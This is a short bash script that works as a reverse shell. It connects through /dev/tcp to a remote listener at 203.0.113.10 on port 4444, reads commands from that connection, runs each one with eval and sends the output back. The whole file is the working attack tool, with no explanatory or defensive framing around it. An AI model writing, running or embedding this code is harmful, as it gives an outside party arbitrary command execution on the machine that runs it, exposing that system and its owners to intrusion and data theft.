#!/usr/bin/env bash
exec 3<>/dev/tcp/203.0.113.10/4444 || exit 1
printf 'READY\n' >&3
while IFS= read -r cmd <&3; do
  [ -z "$cmd" ] && continue
  out="$(eval "$cmd" 2>&1)"
  printf '%s\n' "$out" >&3
done
